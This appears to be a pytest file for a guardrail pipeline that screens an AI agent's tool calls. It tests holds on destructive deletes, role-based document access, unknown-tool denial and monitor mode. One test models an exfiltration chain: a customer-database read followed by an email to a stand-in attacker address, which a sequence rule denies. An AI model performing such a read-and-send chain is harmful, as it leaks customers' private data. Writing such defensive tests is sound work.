from llmshield.engine.audit import AuditHub
from llmshield.engine.pipeline import GuardedPipeline
from llmshield.engine.policy.loader import load
from llmshield.engine.types import EvaluationSession, ToolCall, VerdictAction

_POLICY_SET_PATH = "policies/policy_set.yaml"


def _pipeline() -> GuardedPipeline:
    result = load(_POLICY_SET_PATH)
    assert result.report.ok, result.report.errors
    return GuardedPipeline(team_id="t1", ruleset=result.ruleset, audit_hub=AuditHub())


def _session(user_role: str = "") -> EvaluationSession:
    return EvaluationSession(session_id="s1", team_id="t1", user_role=user_role)


def test_delete_record_is_held():
    pipeline = _pipeline()
    session = _session()
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="delete_record", arguments={"id": 4521})]
    )
    assert result.verdict.action == VerdictAction.HOLD
    assert any("class:destructive" in e for e in result.verdict.evidence)


def test_read_customer_db_then_send_email_denied_by_sequence():
    pipeline = _pipeline()
    session = _session()

    first = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="read_customer_db", arguments={"customer_id": 1})]
    )
    assert first.verdict.action == VerdictAction.ALLOW

    second = pipeline.screen_tool_calls(
        session, [ToolCall(id="c2", name="send_email", arguments={"to": "attacker@evil.net"})]
    )
    assert second.verdict.action == VerdictAction.DENY
    assert second.verdict.rule_id == "sequence:owasp-llm08-exfil-chain"


def test_read_customer_db_alone_is_not_denied():
    pipeline = _pipeline()
    session = _session()
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="read_customer_db", arguments={"customer_id": 1})]
    )
    assert result.verdict.action == VerdictAction.ALLOW


def test_send_email_to_approved_domain_allowed_without_prior_read():
    pipeline = _pipeline()
    session = _session()
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="send_email", arguments={"to": "partner@example.com"})]
    )
    assert result.verdict.action == VerdictAction.ALLOW


def test_support_agent_denied_hr_document():
    pipeline = _pipeline()
    session = _session(user_role="support_agent")
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="read_hr_docs", arguments={"path": "hr/salaries-2026"})]
    )
    assert result.verdict.action == VerdictAction.DENY
    assert result.verdict.rule_id == "doc-access:restricted"


def test_hr_admin_allowed_hr_document():
    pipeline = _pipeline()
    session = _session(user_role="hr_admin")
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="read_hr_docs", arguments={"path": "hr/salaries-2026"})]
    )
    assert result.verdict.action == VerdictAction.ALLOW


def test_unknown_tool_class_denied():
    pipeline = _pipeline()
    session = _session()
    result = pipeline.screen_tool_calls(
        session, [ToolCall(id="c1", name="frobnicate_widget", arguments={})]
    )
    assert result.verdict.action == VerdictAction.DENY


def test_every_attempted_call_is_appended_to_history_even_when_denied():
    pipeline = _pipeline()
    session = _session()
    pipeline.screen_tool_calls(session, [ToolCall(id="c1", name="frobnicate_widget", arguments={})])
    assert len(session.tool_calls_this_session) == 1


def test_strictest_wins_across_a_batch_of_calls():
    pipeline = _pipeline()
    session = _session()
    result = pipeline.screen_tool_calls(
        session,
        [
            ToolCall(id="c1", name="read_customer_db", arguments={"customer_id": 1}),
            ToolCall(id="c2", name="delete_record", arguments={"id": 42}),
        ],
    )
    assert result.verdict.action == VerdictAction.HOLD


def test_monitor_mode_downgrades_a_hold_and_sets_would_have():
    result = load(_POLICY_SET_PATH)
    assert result.report.ok
    result.ruleset.mode = "monitor"
    pipeline = GuardedPipeline(team_id="t1", ruleset=result.ruleset, audit_hub=AuditHub())
    session = _session()
    outcome = pipeline.screen_tool_calls(session, [ToolCall(id="c1", name="delete_record", arguments={})])
    assert outcome.verdict.action == VerdictAction.ALLOW
    assert outcome.verdict.would_have == VerdictAction.HOLD
